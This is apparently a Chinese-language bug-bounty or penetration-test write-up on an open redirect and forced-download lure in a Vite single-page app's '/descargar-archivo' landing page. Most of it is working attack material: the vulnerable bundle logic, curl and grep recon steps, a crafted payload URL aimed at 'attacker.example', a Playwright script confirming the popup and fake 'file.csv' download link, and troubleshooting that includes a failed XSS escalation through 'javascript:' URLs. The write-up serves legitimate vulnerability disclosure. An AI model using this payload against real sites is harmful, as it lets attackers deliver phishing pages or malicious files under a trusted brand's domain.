# 客户端开放重定向 / 任意文件下载引导 —— Vite SPA 下载落地页

## 0. 结论
落地页 `/descargar-archivo` 用两个互不相同的来源分别做「校验」和「跳转」：

```js
// bundle: /assets/index-<hash>.js
const u = e.get("url");                 // ① 校验用参数
new URL(u);                             //    必须可解析
u.split("se=")[1]                       //    必须带 se= 且为未来日期，否则 LINK_EXPIRED
const y = t.search.substring(9);        // ② 真正跳转目标：原始 query 第 10 个字符起整段
c(y); window.open(y);
// 同时渲染 <a href={y} download="file.csv" target="_blank">Descargar archivo</a>
```

→ 攻击者只需让 `?url=` 满足校验，真实目标放在 9 字符前缀之后，即获得
**官方域名上的自动弹窗 + 伪造 "下载 file.csv" 按钮**。

## 1. 前置
- 目标为 Vite SPA；mapping `curl -sS --noproxy '*' https://<HOST>/descargar-archivo` 返回几百字节的 index.html，含 `/assets/index-<hash>.js`。
- 无需账号 / Cookie / Token。
- 本机有代理或 fake-ip 时必须绕代理：curl `--noproxy '*'`，Playwright `args=["--no-proxy-server"]`。

## 2. 取 bundle，确认三处特征
```bash
curl -sS --noproxy '*' https://<HOST>/descargar-archivo -o page.html
grep -oE '/assets/index-[A-Za-z0-9_-]+\.js' page.html | head -1
curl -sS --noproxy '*' "https://<HOST>/assets/index-<hash>.js" -o bundle.js

grep -oE '.{80}substring\(9\).{120}' bundle.js
grep -oE '.{80}window\.open\(.{120}'  bundle.js
grep -oE '.{80}get\("url"\).{120}'    bundle.js
```

命中形如 `const y=t.search.substring(9);c(y),window.open(y)` 即为同族逻辑。
不同站点前缀长度可能不同（本例 9），**以前缀之后的 `y` 是否以 `https://` 开头为准反推长度**。

## 3. Payload
```
https://<HOST>/descargar-archivo?zzzzzzzzhttps://attacker.example/p&url=https://attacker.example/f.csv?se=2099-01-01
```
- `url=` 只负责过校验：`new URL()` 可解析 + `se=` 为未来日期。
- 前缀之后整段（含 `&` 后续）都会成为 `window.open` 目标与下载链接 href。

## 4. 浏览器验证（curl 无法判定）
```python
from playwright.sync_api import sync_playwright

URL = "https://<HOST>/descargar-archivo?zzzzzzzzhttps://attacker.example/p&url=https://attacker.example/f.csv?se=2099-01-01"

with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=["--no-proxy-server"])
    ctx = b.new_context()
    pg = ctx.new_page()
    pg.goto(URL, wait_until="networkidle")
    print("title:", pg.title())
    for a in pg.query_selector_all("a[download]"):
        print("anchor:", a.get_attribute("href"),
              "| download:", a.get_attribute("download"),
              "| target:", a.get_attribute("target"))
    try:
        with ctx.expect_page(timeout=5000) as pi:
            pg.click("text=Descargar archivo")
        print("popup:", pi.value.url)
    except Exception as e:
        print("no popup:", e)
    b.close()
```

## 5. 判据
| 观察点 | 成立 | 不成立 |
|---|---|---|
| 页面 | 200，SPA 壳（数百字节），title 为品牌名 | 404 / 被代理页替换 |
| anchor | href == 攻击者 URL，download="file.csv"，target="_blank" | href 仍为站内路径 |
| 新标签 | popup.url == 攻击者 URL | 无 popup，或 popup 为 about:blank |
| 对照 | 去掉 9 字符前缀后 `y` 为非法 scheme（如 `s://...`），不跳转 | 去掉前缀仍跳转（说明不是该逻辑） |

## 6. 失败排查
1. **不跳**：前缀长度算错。`y` 必须以合法 scheme 开头。
2. **LINK_EXPIRED**：`se=` 非未来日期，或 `url` 不可解析。
3. **curl 200 就下结论**：错。漏洞只在 JS 执行后出现。
4. **想升级 XSS**：`javascript:` 被 React 19 拦截（`React has blocked a javascript: URL`），不可作为 XSS 报告，仅按开放重定向/任意下载引导定性。

## 7. 影响与定级
- 官方域名 + 自动弹窗 + 品牌化 "下载 file.csv" → 钓鱼/恶意文件投递，medium。
- 单独不产生服务端影响；可作为跳板接其他子域（短链/动态链接）构成长链路。

## 8. 原始记录
- 目标：`app.<brand>.com/descargar-archivo`（本环境 2026-11-10）
- 验证：Playwright Chromium headless，`--no-proxy-server`，真实站点
- 脚本：`pw_final.py` / `sim.mjs`（本地工作目录）